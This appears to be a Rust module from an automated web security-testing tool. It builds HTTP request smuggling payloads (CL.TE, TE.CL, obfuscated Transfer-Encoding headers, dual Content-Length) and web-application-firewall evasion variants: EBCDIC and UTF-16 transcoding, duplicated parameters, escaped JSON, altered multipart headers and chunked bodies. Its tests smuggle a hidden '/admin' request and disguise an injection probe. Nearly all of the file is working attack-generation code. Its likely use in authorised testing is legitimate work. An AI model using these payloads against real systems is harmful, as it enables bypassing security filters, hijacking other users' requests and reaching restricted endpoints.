//! Compiled test plans over raw HTTP: request smuggling variants, and
//! encodings of one blocked request that a filter may read differently from
//! the application behind it. The model names the requests; the byte-level
//! work, which it easily gets wrong, is done here.

use serde_json::Value;
use url::form_urlencoded;

use crate::wire::{Built, Spec, build};

pub const DESYNC_VARIANTS: &[&str] = &[
    "cl_te",
    "te_cl",
    "te_obf_vtab",
    "te_obf_tab",
    "te_obf_space_colon",
    "dual_cl",
];

/// The carrier with `smuggled` hidden in its body, so that a front end and a
/// back end that disagree on framing split it differently.
pub fn desync(
    variant: &str,
    carrier: &Spec,
    url: &url::Url,
    smuggled: &[u8],
) -> Result<Built, String> {
    let smuggled = std::str::from_utf8(smuggled).map_err(|_| "smuggled request is not text")?;
    let after_last_chunk = format!("0\r\n\r\n{smuggled}");
    let te = |name: &str| (name.to_string(), "chunked".to_string());
    let cl = |n: usize| ("Content-Length".to_string(), n.to_string());
    // CL.TE: the whole body by length, an empty chunked body by encoding.
    let cl_te = |name: &str| {
        (
            vec![cl(after_last_chunk.len()), te(name)],
            after_last_chunk.clone(),
        )
    };
    let (framing, body) = match variant {
        "cl_te" => cl_te("Transfer-Encoding"),
        "te_obf_vtab" => cl_te("Transfer-Encoding\u{b}"),
        "te_obf_tab" => cl_te("Transfer-Encoding\t"),
        "te_obf_space_colon" => cl_te("Transfer-Encoding "),
        "te_cl" => {
            // By length the body ends after the chunk size line.
            let size = format!("{:x}\r\n", smuggled.len());
            (
                vec![cl(size.len()), te("Transfer-Encoding")],
                format!("{size}{smuggled}\r\n0\r\n\r\n"),
            )
        }
        "dual_cl" => (vec![cl(smuggled.len()), cl(0)], smuggled.to_string()),
        other => return Err(format!("unknown variant {other:?}")),
    };
    let mut spec = carrier.clone();
    if spec.raw.is_some() {
        return Err("the carrier must be given as method, headers and body, not raw_wire".into());
    }
    if spec.method.trim().is_empty() {
        spec.method = "POST".into();
    }
    spec.strict = false;
    spec.headers.retain(|(k, _)| {
        !k.eq_ignore_ascii_case("content-length") && !k.eq_ignore_ascii_case("transfer-encoding")
    });
    spec.headers.extend(framing);
    spec.body = body;
    build(&spec, url)
}

/// ASCII to EBCDIC code page 037.
#[rustfmt::skip]
const IBM037: [u8; 128] = [0x00, 0x01, 0x02, 0x03, 0x37, 0x2d, 0x2e, 0x2f, 0x16, 0x05, 0x25, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f, 0x10, 0x11, 0x12, 0x13, 0x3c, 0x3d, 0x32, 0x26, 0x18, 0x19, 0x3f, 0x27, 0x1c, 0x1d, 0x1e, 0x1f, 0x40, 0x5a, 0x7f, 0x7b, 0x5b, 0x6c, 0x50, 0x7d, 0x4d, 0x5d, 0x5c, 0x4e, 0x6b, 0x60, 0x4b, 0x61, 0xf0, 0xf1, 0xf2, 0xf3, 0xf4, 0xf5, 0xf6, 0xf7, 0xf8, 0xf9, 0x7a, 0x5e, 0x4c, 0x7e, 0x6e, 0x6f, 0x7c, 0xc1, 0xc2, 0xc3, 0xc4, 0xc5, 0xc6, 0xc7, 0xc8, 0xc9, 0xd1, 0xd2, 0xd3, 0xd4, 0xd5, 0xd6, 0xd7, 0xd8, 0xd9, 0xe2, 0xe3, 0xe4, 0xe5, 0xe6, 0xe7, 0xe8, 0xe9, 0xba, 0xe0, 0xbb, 0xb0, 0x6d, 0x79, 0x81, 0x82, 0x83, 0x84, 0x85, 0x86, 0x87, 0x88, 0x89, 0x91, 0x92, 0x93, 0x94, 0x95, 0x96, 0x97, 0x98, 0x99, 0xa2, 0xa3, 0xa4, 0xa5, 0xa6, 0xa7, 0xa8, 0xa9, 0xc0, 0x4f, 0xd0, 0xa1, 0x07];
/// ASCII to EBCDIC code page 500.
#[rustfmt::skip]
const IBM500: [u8; 128] = [0x00, 0x01, 0x02, 0x03, 0x37, 0x2d, 0x2e, 0x2f, 0x16, 0x05, 0x25, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f, 0x10, 0x11, 0x12, 0x13, 0x3c, 0x3d, 0x32, 0x26, 0x18, 0x19, 0x3f, 0x27, 0x1c, 0x1d, 0x1e, 0x1f, 0x40, 0x4f, 0x7f, 0x7b, 0x5b, 0x6c, 0x50, 0x7d, 0x4d, 0x5d, 0x5c, 0x4e, 0x6b, 0x60, 0x4b, 0x61, 0xf0, 0xf1, 0xf2, 0xf3, 0xf4, 0xf5, 0xf6, 0xf7, 0xf8, 0xf9, 0x7a, 0x5e, 0x4c, 0x7e, 0x6e, 0x6f, 0x7c, 0xc1, 0xc2, 0xc3, 0xc4, 0xc5, 0xc6, 0xc7, 0xc8, 0xc9, 0xd1, 0xd2, 0xd3, 0xd4, 0xd5, 0xd6, 0xd7, 0xd8, 0xd9, 0xe2, 0xe3, 0xe4, 0xe5, 0xe6, 0xe7, 0xe8, 0xe9, 0x4a, 0xe0, 0x5a, 0x5f, 0x6d, 0x79, 0x81, 0x82, 0x83, 0x84, 0x85, 0x86, 0x87, 0x88, 0x89, 0x91, 0x92, 0x93, 0x94, 0x95, 0x96, 0x97, 0x98, 0x99, 0xa2, 0xa3, 0xa4, 0xa5, 0xa6, 0xa7, 0xa8, 0xa9, 0xc0, 0xbb, 0xd0, 0xa1, 0x07];

/// `s` in the character set, if every character has a place in it.
fn transcode(s: &str, charset: &str) -> Option<Vec<u8>> {
    let ebcdic = |t: &[u8; 128]| {
        s.chars()
            .map(|c| t.get(c as usize).copied())
            .collect::<Option<Vec<u8>>>()
    };
    match charset {
        "ibm037" => ebcdic(&IBM037),
        "ibm500" => ebcdic(&IBM500),
        "utf-16be" => Some(s.encode_utf16().flat_map(u16::to_be_bytes).collect()),
        "utf-16le" => Some(s.encode_utf16().flat_map(u16::to_le_bytes).collect()),
        _ => None,
    }
}

fn percent(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("%{b:02x}")).collect()
}

fn pairs(s: &str) -> Vec<(String, String)> {
    form_urlencoded::parse(s.as_bytes()).into_owned().collect()
}

fn encode(pairs: &[(String, String)]) -> String {
    form_urlencoded::Serializer::new(String::new())
        .extend_pairs(pairs)
        .finish()
}

/// Each parameter whose value differs from the benign one, sent twice.
fn duplicated(
    probe: &[(String, String)],
    benign: &[(String, String)],
    benign_first: bool,
) -> Option<Vec<(String, String)>> {
    let mut out = Vec::new();
    let mut changed = false;
    for (k, v) in probe {
        match benign.iter().find(|(b, w)| b == k && w != v) {
            Some(b) if benign_first => {
                out.extend([b.clone(), (k.clone(), v.clone())]);
                changed = true;
            }
            Some(b) => {
                out.extend([(k.clone(), v.clone()), b.clone()]);
                changed = true;
            }
            None => out.push((k.clone(), v.clone())),
        }
    }
    changed.then_some(out)
}

/// JSON with the letters of keys, string values, or both written as `\uXXXX`.
fn escaped_json(v: &Value, keys: bool, values: bool) -> String {
    let text = |s: &str, on: bool| -> String {
        if !on {
            return Value::from(s).to_string();
        }
        let inner: String = s.encode_utf16().map(|u| format!("\\u{u:04x}")).collect();
        format!("\"{inner}\"")
    };
    match v {
        Value::String(s) => text(s, values),
        Value::Array(a) => {
            let items: Vec<_> = a.iter().map(|x| escaped_json(x, keys, values)).collect();
            format!("[{}]", items.join(","))
        }
        Value::Object(o) => {
            let items: Vec<_> = o
                .iter()
                .map(|(k, x)| format!("{}:{}", text(k, keys), escaped_json(x, keys, values)))
                .collect();
            format!("{{{}}}", items.join(","))
        }
        other => other.to_string(),
    }
}

fn chunked(body: &str, size: usize, ext: &str) -> String {
    let chars: Vec<char> = body.chars().collect();
    let mut out = String::new();
    for c in chars.chunks(size) {
        let c: String = c.iter().collect();
        out.push_str(&format!("{:x}{ext}\r\n{c}\r\n", c.len()));
    }
    out + "0\r\n\r\n"
}

fn header<'a>(s: &'a Spec, name: &str) -> Option<&'a str> {
    s.headers
        .iter()
        .find(|(k, _)| k.trim().eq_ignore_ascii_case(name))
        .map(|(_, v)| v.as_str())
}

/// The spec with a new body and, if given, content type; its length is set
/// anew when it is built.
fn with_body(s: &Spec, content_type: Option<&str>, body: String) -> Spec {
    let mut out = s.clone();
    out.headers.retain(|(k, _)| {
        !k.eq_ignore_ascii_case("content-length") && !k.eq_ignore_ascii_case("transfer-encoding")
    });
    if let Some(ct) = content_type {
        out.headers
            .retain(|(k, _)| !k.eq_ignore_ascii_case("content-type"));
        out.headers.push(("Content-Type".into(), ct.into()));
    }
    out.body = body;
    out
}

pub struct Variant {
    pub name: String,
    pub spec: Spec,
    pub url: url::Url,
}

/// Forms of `probe` that mean the same to a conforming server. Only those
/// that apply to its kind of body are made.
pub fn waf_variants(
    probe: &Spec,
    probe_url: &url::Url,
    benign: &Spec,
    benign_url: &url::Url,
) -> Vec<Variant> {
    let mut out: Vec<Variant> = Vec::new();
    let mut add = |name: &str, spec: Spec, url: &url::Url| {
        out.push(Variant {
            name: name.into(),
            spec,
            url: url.clone(),
        });
    };
    let ct = header(probe, "content-type").unwrap_or("").to_string();
    let kind = ct
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    let body = &probe.body;

    if kind == "application/x-www-form-urlencoded" && !body.is_empty() {
        let form = pairs(body);
        for charset in ["ibm037", "ibm500", "utf-16be", "utf-16le"] {
            let coded: Option<Vec<String>> = form
                .iter()
                .map(|(k, v)| {
                    Some(format!(
                        "{}={}",
                        percent(&transcode(k, charset)?),
                        percent(&transcode(v, charset)?)
                    ))
                })
                .collect();
            if let Some(coded) = coded {
                let ct = format!("{kind}; charset={charset}");
                add(
                    &format!("form_{charset}"),
                    with_body(probe, Some(&ct), coded.join("&")),
                    probe_url,
                );
            }
        }
        for (name, ct) in [
            ("form_type_param", "application/x-www-form-urlencoded; x=y"),
            (
                "form_type_case",
                "Application/X-WWW-Form-Urlencoded ;charset=\"utf-8\"",
            ),
        ] {
            add(name, with_body(probe, Some(ct), body.clone()), probe_url);
        }
        let other = pairs(&benign.body);
        for (name, first) in [
            ("form_dup_benign_first", true),
            ("form_dup_benign_last", false),
        ] {
            if let Some(p) = duplicated(&form, &other, first) {
                add(name, with_body(probe, None, encode(&p)), probe_url);
            }
        }
    }
    if (kind == "application/json" || kind.ends_with("+json"))
        && let Ok(v) = serde_json::from_str::<Value>(body)
    {
        for (name, keys, values) in [
            ("json_escaped_values", false, true),
            ("json_escaped_keys", true, false),
            ("json_escaped_all", true, true),
        ] {
            add(
                name,
                with_body(probe, None, escaped_json(&v, keys, values)),
                probe_url,
            );
        }
    }
    if kind == "multipart/form-data"
        && let Some(b) = ct
            .split(';')
            .filter_map(|p| p.split_once('='))
            .find(|(k, _)| k.trim().eq_ignore_ascii_case("boundary"))
            .map(|(_, v)| v.trim())
    {
        let ct = if b.starts_with('"') {
            format!("multipart/form-data; boundary={}", b.trim_matches('"'))
        } else {
            format!("multipart/form-data; boundary=\"{b}\"")
        };
        add(
            "multipart_boundary_quotes",
            with_body(probe, Some(&ct), body.clone()),
            probe_url,
        );
        for (name, to) in [
            (
                "multipart_disposition_case",
                "cOnTeNt-DiSpOsItIoN: FORM-DATA",
            ),
            (
                "multipart_disposition_space",
                "Content-Disposition:\tform-data ",
            ),
        ] {
            let b = body.replace("Content-Disposition: form-data", to);
            if b != *body {
                add(name, with_body(probe, None, b), probe_url);
            }
        }
    }
    if !body.is_empty() {
        for (name, size, ext) in [("chunked_small", 3, ""), ("chunked_extension", 8, ";x=1")] {
            let mut s = with_body(probe, None, chunked(body, size, ext));
            s.headers
                .push(("Transfer-Encoding".into(), "chunked".into()));
            add(name, s, probe_url);
        }
    }
    if let Some(q) = probe_url.query() {
        let other = pairs(benign_url.query().unwrap_or(""));
        for (name, first) in [
            ("query_dup_benign_first", true),
            ("query_dup_benign_last", false),
        ] {
            if let Some(p) = duplicated(&pairs(q), &other, first) {
                let mut u = probe_url.clone();
                u.set_query(Some(&encode(&p)));
                add(name, probe.clone(), &u);
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn post(ct: &str, body: &str) -> Spec {
        Spec {
            method: "POST".into(),
            headers: vec![("Content-Type".into(), ct.into())],
            body: body.into(),
            ..Spec::default()
        }
    }

    #[test]
    fn desync_framing_splits_where_it_should() {
        let u = url::Url::parse("http://a.example.com/").unwrap();
        let hidden = b"GET /admin HTTP/1.1\r\nHost: a.example.com\r\n\r\n";
        for v in DESYNC_VARIANTS {
            let b =
                String::from_utf8(desync(v, &Spec::default(), &u, hidden).unwrap().bytes).unwrap();
            let (head, body) = b.split_once("\r\n\r\n").unwrap();
            let lens: Vec<usize> = head
                .lines()
                .filter_map(|l| l.strip_prefix("Content-Length: "))
                .map(|n| n.parse().unwrap())
                .collect();
            let hidden = std::str::from_utf8(hidden).unwrap();
            match *v {
                "te_cl" => {
                    assert!(body[lens[0]..].starts_with(hidden), "{v}");
                    assert_eq!(
                        usize::from_str_radix(body[..lens[0]].trim(), 16),
                        Ok(hidden.len())
                    );
                    assert!(body.ends_with("\r\n0\r\n\r\n"));
                }
                "dual_cl" => assert_eq!((lens, body), (vec![hidden.len(), 0], hidden)),
                _ => {
                    assert_eq!(lens, [body.len()], "{v}");
                    assert_eq!(body.strip_prefix("0\r\n\r\n"), Some(hidden), "{v}");
                }
            }
        }
        assert!(desync("nope", &Spec::default(), &u, hidden).is_err());
    }

    #[test]
    fn variants_mean_the_same_request() {
        let u = url::Url::parse("http://a.example.com/s?q=%3Cx%3E").unwrap();
        let ok = url::Url::parse("http://a.example.com/s?q=lamp").unwrap();
        let form = "application/x-www-form-urlencoded";
        let v = waf_variants(&post(form, "id=1'"), &u, &post(form, "id=1"), &ok);
        let get = |n: &str| v.iter().find(|x| x.name == n).unwrap();
        assert_eq!(get("form_ibm037").spec.body, "%89%84=%f1%7d");
        assert_eq!(get("form_utf-16le").spec.body, "%69%00%64%00=%31%00%27%00");
        assert_eq!(get("form_dup_benign_last").spec.body, "id=1%27&id=1");
        assert_eq!(
            get("query_dup_benign_first").url.query(),
            Some("q=lamp&q=%3Cx%3E")
        );
        assert_eq!(
            get("chunked_small").spec.body,
            "3\r\nid=\r\n2\r\n1'\r\n0\r\n\r\n"
        );
        assert!(v.len() <= 24);

        let body = r#"{"q":["<x>",1],"n":null}"#;
        let v = waf_variants(&post("application/json", body), &ok, &post("", ""), &ok);
        let all = &v
            .iter()
            .find(|x| x.name == "json_escaped_all")
            .unwrap()
            .spec
            .body;
        assert!(!all.contains("<x>"));
        assert_eq!(
            serde_json::from_str::<Value>(all).unwrap(),
            serde_json::from_str::<Value>(body).unwrap()
        );
    }
}
